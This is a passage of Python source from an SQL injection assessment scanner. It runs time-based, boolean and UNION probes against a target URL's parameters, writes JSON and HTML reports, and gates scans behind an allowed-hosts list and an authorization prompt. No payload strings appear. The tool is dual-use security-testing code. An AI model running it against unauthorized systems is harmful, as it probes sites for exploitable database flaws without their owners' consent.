                            "Transient network variance filtered on '%s' (Confirmation delta: +%.2fs)",
                            param_name,
                            conf_delta,
                        )
                else:
                    logger.warning(
                        "Time-based probe '%s' on '%s' timed out on confirmation; marking inconclusive "
                        "(could indicate rate limiting, WAF blocking, or slow server).",
                        probe_label,
                        param_name,
                    )

            raw_req_str = format_raw_request(base_url, injected)
            if resp is not None:
                heuristics, db_error = self.evaluate_heuristics(
                    baseline,
                    resp,
                    resp_time,
                    time_delay_detected=delay_detected,
                    time_delay_confirmed=time_confirmed,
                    timed_out=False,
                    size_threshold=eff_size,
                    similarity_threshold=eff_similarity,
                )
                results.append(
                    build_probe_result(
                        parameter=param_name,
                        probe_type=f"Time-Based SQLi ({probe_label})",
                        probe_value=probe,
                        baseline=baseline,
                        heuristics=heuristics,
                        status_code=resp.status_code,
                        response_time=resp_time,
                        response_size=len(resp.content),
                        db_error_matched=db_error,
                        raw_request=raw_req_str,
                        raw_response_snippet=resp.text[:300],
                    )
                )
            else:
                heuristics = HeuristicScore(
                    time_delay_detected=True,
                    time_delay_confirmed=False,
                    timed_out=True,
                    size_divergence_threshold=eff_size,
                    similarity_threshold=eff_similarity,
                )
                results.append(
                    build_probe_result(
                        parameter=param_name,
                        probe_type=f"Time-Based SQLi ({probe_label})",
                        probe_value=probe,
                        baseline=baseline,
                        heuristics=heuristics,
                        status_code=0,
                        response_time=resp_time,
                        response_size=0,
                        db_error_matched=None,
                        raw_request=raw_req_str,
                        raw_response_snippet="[Inconclusive: Request Timed Out]",
                        anomaly_override=False,
                    )
                )
        return results

    def _run_union_probe(
        self,
        union_detector: UnionDetector,
        base_url: str,
        test_params: Dict[str, str],
        param_name: str,
        orig_val: str,
        baseline: Baseline,
        eff_size: float,
        eff_similarity: float,
    ) -> ProbeResult:
        evidence = union_detector.assess(
            base_url=base_url,
            parameter=param_name,
            original_value=orig_val,
            baseline=baseline,
            parameters=test_params,
        )
        union_heuristics = HeuristicScore(
            syntax_error_detected=bool(evidence.database_error),
            boolean_differential_confirmed=evidence.detected,
            size_divergence_threshold=eff_size,
            similarity_threshold=eff_similarity,
        )
        raw_req = (
            format_raw_request(base_url, inject_parameter(test_params, param_name, evidence.winning_payload))
            if evidence.winning_payload
            else f"UNION assessment on parameter '{param_name}' (up to {union_detector.max_union_columns} cols)"
        )
        return build_probe_result(
            parameter=param_name,
            probe_type="UNION Technique Assessment",
            probe_value=(
                f"Cols: {evidence.candidate_column_count or 'None'} | "
                f"Col#: {evidence.reflected_column_index or 'None'} | "
                f"Reflected: {evidence.marker_reflected} | "
                f"Confidence: {evidence.confidence}"
            ),
            baseline=baseline,
            heuristics=union_heuristics,
            status_code=evidence.status_code if evidence.status_code is not None else baseline.status_code,
            response_time=evidence.response_time if evidence.response_time is not None else baseline.response_time,
            response_size=evidence.response_size if evidence.response_size is not None else baseline.response_size,
            db_error_matched=evidence.database_error,
            raw_request=raw_req,
            raw_response_snippet=evidence.reason,
            anomaly_override=evidence.detected,
        )

    def execute_assessment(self, target_url: str) -> Optional[AssessmentReport]:
        if not validate_url(target_url):
            logger.error("Validation Error: Invalid URL structure.")
            return None

        if not self.is_target_allowed(target_url):
            logger.error(
                "Scope Error: Target '%s' is not in authorized list (%s).",
                target_url,
                ", ".join(sorted(self.allowed_hosts)),
            )
            return None

        logger.info("Connecting to target to establish benchmark baseline...")
        baseline = self.establish_baseline(target_url, sample_count=3)
        if not baseline:
            logger.error("Failed to establish baseline: Target unreachable.")
            return None

        eff_similarity, eff_size = self._compute_effective_thresholds(baseline)
        logger.info(
            "Baseline Established: HTTP %d | %d bytes | Latency: %.4fs (±%.4fs) | Stability: %.2f%% | Size Jitter: %dB",
            baseline.status_code,
            baseline.response_size,
            baseline.response_time,
            baseline.jitter_std_dev,
            baseline.stability_ratio * 100,
            baseline.size_jitter,
        )

        base_url, test_params, used_default = parse_target_components(target_url)
        if used_default:
            logger.warning("No URL query parameters discovered; testing default parameter 'id=1'")

        union_detector = UnionDetector(
            send_request=self.send_request,
            error_detector=detect_db_errors,
            similarity_threshold=eff_similarity,
            max_union_columns=10,
        )

        results: List[ProbeResult] = []
        for param_name, orig_val in test_params.items():
            args = (base_url, test_params, param_name, orig_val, baseline, eff_size, eff_similarity)
            results.extend(self._run_syntax_probes(*args))
            results.extend(self._run_boolean_probes(*args))
            results.extend(self._run_time_probes(*args))
            results.append(self._run_union_probe(union_detector, *args))

        anomalies = [r for r in results if r.anomaly_detected]
        return AssessmentReport(
            target_url=target_url,
            scan_timestamp=time.time(),
            baseline={
                "status_code": baseline.status_code,
                "response_time": round(baseline.response_time, 4),
                "response_size": baseline.response_size,
                "jitter_std_dev": baseline.jitter_std_dev,
                "stability_ratio": baseline.stability_ratio,
                "size_jitter": baseline.size_jitter,
            },
            probes_run=len(results),
            anomalies_found=len(anomalies),
            results=[asdict(r) for r in results],
        )


def generate_html_report(report: AssessmentReport, output_path: str) -> None:
    """Generate a clean, standalone, XSS-escaped HTML report with expandable details."""
    scan_date = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(report.scan_timestamp))
    rows = []

    for index, item in enumerate(report.results, 1):
        is_anomaly = item["anomaly_detected"]
        badge_class = "badge-danger" if is_anomaly else "badge-success"
        badge_text = "ANOMALY" if is_anomaly else "NORMAL"
        error_html = (
            f"<div class='db-error'><strong>Error:</strong> {html.escape(item['db_error_matched'])}</div>"
            if item.get("db_error_matched")
            else ""
        )
        raw_req = html.escape(item.get("raw_request") or "N/A")
        raw_resp = html.escape(item.get("raw_response_snippet") or "N/A")

        rows.append(
            f"""
        <tr class="{'row-anomaly' if is_anomaly else ''}">
            <td>{index}</td>
            <td><code>{html.escape(item['parameter'])}</code></td>
            <td>{html.escape(item['probe_type'])}</td>
            <td><code>{html.escape(item['probe_value'])}</code></td>
            <td><span class="badge {badge_class}">{badge_text}</span></td>
            <td>HTTP {item['status_code']}</td>
            <td>{item['size_delta']:+d} B</td>
            <td>{item['response_time']:.3f}s</td>
            <td>
                <details>
                    <summary>View Details</summary>
                    <div class="details-pane">
                        {error_html}
                        <div><strong>Raw Request:</strong><pre>{raw_req}</pre></div>
                        <div><strong>Response Snippet:</strong><pre>{raw_resp}</pre></div>
                    </div>
                </details>
            </td>
        </tr>"""
        )

    html_content = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>SQL Assessment Report - {html.escape(report.target_url)}</title>
    <style>
        :root {{
            --bg-color: #0f172a;
            --card-bg: #1e293b;
            --text-color: #f8fafc;
            --text-muted: #94a3b8;
            --border-color: #334155;
            --danger: #ef4444;
            --danger-bg: rgba(239, 68, 68, 0.15);
            --success: #10b981;
        }}
        body {{
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
            background: var(--bg-color);
            color: var(--text-color);
            margin: 0;
            padding: 24px;
        }}
        .container {{ max-width: 1200px; margin: 0 auto; }}
        header {{ margin-bottom: 24px; border-bottom: 1px solid var(--border-color); padding-bottom: 16px; }}
        h1 {{ margin: 0 0 8px 0; color: #60a5fa; }}
        .metrics-grid {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap: 16px; margin-bottom: 24px; }}
        .metric-card {{ background: var(--card-bg); border: 1px solid var(--border-color); border-radius: 8px; padding: 16px; }}
        .metric-card h3 {{ margin: 0 0 8px 0; font-size: 14px; color: var(--text-muted); text-transform: uppercase; }}
        .metric-card .value {{ font-size: 24px; font-weight: bold; }}
        .text-danger {{ color: var(--danger); }}
        .text-success {{ color: var(--success); }}
        table {{ width: 100%; border-collapse: collapse; background: var(--card-bg); border-radius: 8px; overflow: hidden; border: 1px solid var(--border-color); }}
        th, td {{ padding: 12px 16px; text-align: left; border-bottom: 1px solid var(--border-color); font-size: 14px; }}
        th {{ background: #0b1329; color: var(--text-muted); font-weight: 600; }}
        tr.row-anomaly {{ background: var(--danger-bg); }}
        .badge {{ padding: 4px 8px; border-radius: 4px; font-size: 12px; font-weight: bold; }}
        .badge-danger {{ background: var(--danger); color: white; }}
        .badge-success {{ background: var(--success); color: white; }}
        code {{ background: #0b1329; padding: 2px 6px; border-radius: 4px; color: #38bdf8; font-size: 13px; }}
        pre {{ background: #0b1329; padding: 8px; border-radius: 4px; overflow-x: auto; color: #cbd5e1; font-size: 12px; margin: 4px 0; }}
        .db-error {{ color: var(--danger); margin-bottom: 6px; }}
        details {{ cursor: pointer; }}
        .details-pane {{ margin-top: 8px; padding: 8px; background: #090e1a; border-radius: 6px; }}
    </style>
</head>
<body>
    <div class="container">
        <header>
            <h1>SQL Assessment Report</h1>
            <p><strong>Target:</strong> {html.escape(report.target_url)} | <strong>Date:</strong> {scan_date}</p>
        </header>

        <div class="metrics-grid">
            <div class="metric-card">
                <h3>Total Probes</h3>
                <div class="value">{report.probes_run}</div>
            </div>
            <div class="metric-card">
                <h3>Anomalies Flagged</h3>
                <div class="value {'text-danger' if report.anomalies_found > 0 else 'text-success'}">{report.anomalies_found}</div>
            </div>
            <div class="metric-card">
                <h3>Baseline Latency</h3>
                <div class="value">{report.baseline['response_time']}s (±{report.baseline.get('jitter_std_dev', 0)}s)</div>
            </div>
            <div class="metric-card">
                <h3>Baseline Size</h3>
                <div class="value">{report.baseline['response_size']} B</div>
            </div>
        </div>

        <h2>Detailed Probe Results</h2>
        <table>
            <thead>
                <tr>
                    <th>#</th>
                    <th>Param</th>
                    <th>Probe Type</th>
                    <th>Probe Value</th>
                    <th>Result</th>
                    <th>Status</th>
                    <th>Delta Size</th>
                    <th>Latency</th>
                    <th>Actions</th>
                </tr>
            </thead>
            <tbody>
                {"".join(rows)}
            </tbody>
        </table>
    </div>
</body>
</html>
"""
    write_text_file(output_path, html_content)
    logger.info("HTML assessment report saved to '%s'", output_path)


def _parse_bounded_int(min_value: int) -> Callable[[str], int]:
    def _validator(raw: str) -> int:
        value = int(raw)
        if value < min_value:
            raise argparse.ArgumentTypeError(f"must be >= {min_value}")
        return value
    return _validator


def _parse_bounded_float(min_value: float, max_value: Optional[float] = None) -> Callable[[str], float]:
    def _validator(raw: str) -> float:
        value = float(raw)
        if not math.isfinite(value) or value < min_value or (max_value is not None and value > max_value):
            upper = f" and <= {max_value}" if max_value is not None else ""
            raise argparse.ArgumentTypeError(f"must be >= {min_value}{upper}")
        return value
    return _validator


def parse_arguments(argv: Optional[List[str]] = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="SQL Assessment Engine - Multi-Vector Differential & Time-Based Security Audit Framework",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("--target", "-t", type=str, help="Target URL with query parameters to audit")
    parser.add_argument(
        "--allow-host",
        action="append",
        dest="allowed_hosts",
        help="Explicitly whitelist additional authorized domain/IP[:port] for assessment (repeatable)",
    )
    parser.add_argument(
        "--timeout",
        type=_parse_bounded_int(1),
        default=8,
        help="Per-request timeout in seconds, >= 1 (default: 8)",
    )
    parser.add_argument(
        "--retries",
        type=_parse_bounded_int(0),
        default=2,
        help="Number of retries on request timeout or 502/503/504, >= 0 (default: 2)",
    )
    parser.add_argument(
        "--verbose", "-v",
        action="store_true",
        help="Enable verbose debug logging (including raw HTTP requests/responses)",
    )
    parser.add_argument(
        "--size-threshold",
        type=_parse_bounded_float(0.0),
        default=0.35,
        help="Size divergence ratio threshold for anomaly detection, >= 0.0 (default: 0.35)",
    )
    parser.add_argument(
        "--similarity-threshold",
        type=_parse_bounded_float(0.0, 1.0),
        default=0.70,
        help="Content similarity threshold in [0.0, 1.0] below which an anomaly is flagged (default: 0.70)",
    )
    parser.add_argument(
        "--output", "-o",
        type=str,
        default="assessment_report.json",
        help="Path to output JSON report file (default: assessment_report.json)",
    )
    parser.add_argument(
        "--html",
        type=str,
        help="Optional path to output standalone HTML report (e.g., report.html)",
    )
    parser.add_argument(
        "--confirm-authorized",
        action="store_true",
        help="Confirm explicit legal authorization to audit the target without prompt",
    )
    return parser.parse_args(argv)


def main() -> None:
    print(DISCLAIMER_BANNER)
    args = parse_arguments()

    if args.verbose:
        logging.getLogger().setLevel(logging.DEBUG)
        logger.setLevel(logging.DEBUG)

    target = args.target or input("Enter target URL to audit: ").strip()
    if not target:
        print("No target provided. Exiting.")
        return

    if not args.confirm_authorized:
        confirm = input("Do you have explicit permission to test this target? [y/N]: ").strip().lower()
        if confirm != "y":
            print("Operation aborted: Authorization is required.")
            return

    allowed = set(DEFAULT_ALLOWED_HOSTS)
    if args.allowed_hosts:
        allowed.update(args.allowed_hosts)

    with ScannerEngine(
        allowed_hosts=allowed,
        timeout=args.timeout,
        retries=args.retries,
        size_divergence_threshold=args.size_threshold,
        similarity_threshold=args.similarity_threshold,
    ) as engine:
        report = engine.execute_assessment(target)

    if report is None:
        return

    print("\n" + "=" * 70)
    print(f"SQL ASSESSMENT REPORT FOR: {report.target_url}")
    print(f"Total Probes:       {report.probes_run}")
    print(f"Anomalies Flagged:  {report.anomalies_found}")
    print("=" * 70)

    for item in report.results:
        flag = "[ANOMALY]" if item["anomaly_detected"] else "[NORMAL] "
        error_str = f" | Error: {item['db_error_matched']}" if item["db_error_matched"] else ""
        print(
            f"{flag} [{item['parameter']}] {item['probe_type']:<32} | "
            f"HTTP: {item['status_code']} | Delta: {item['size_delta']:+d}B{error_str}"
        )

    report_payload = {
        "target_url": report.target_url,
        "scan_timestamp": report.scan_timestamp,
        "baseline": report.baseline,
        "probes_run": report.probes_run,
        "anomalies_found": report.anomalies_found,
        "results": report.results,
    }
    write_text_file(args.output, json.dumps(report_payload, indent=2))
    logger.info("Full SQL assessment report saved to '%s'", args.output)

    if args.html:
        generate_html_report(report, args.html)


if __name__ == "__main__":
    main()
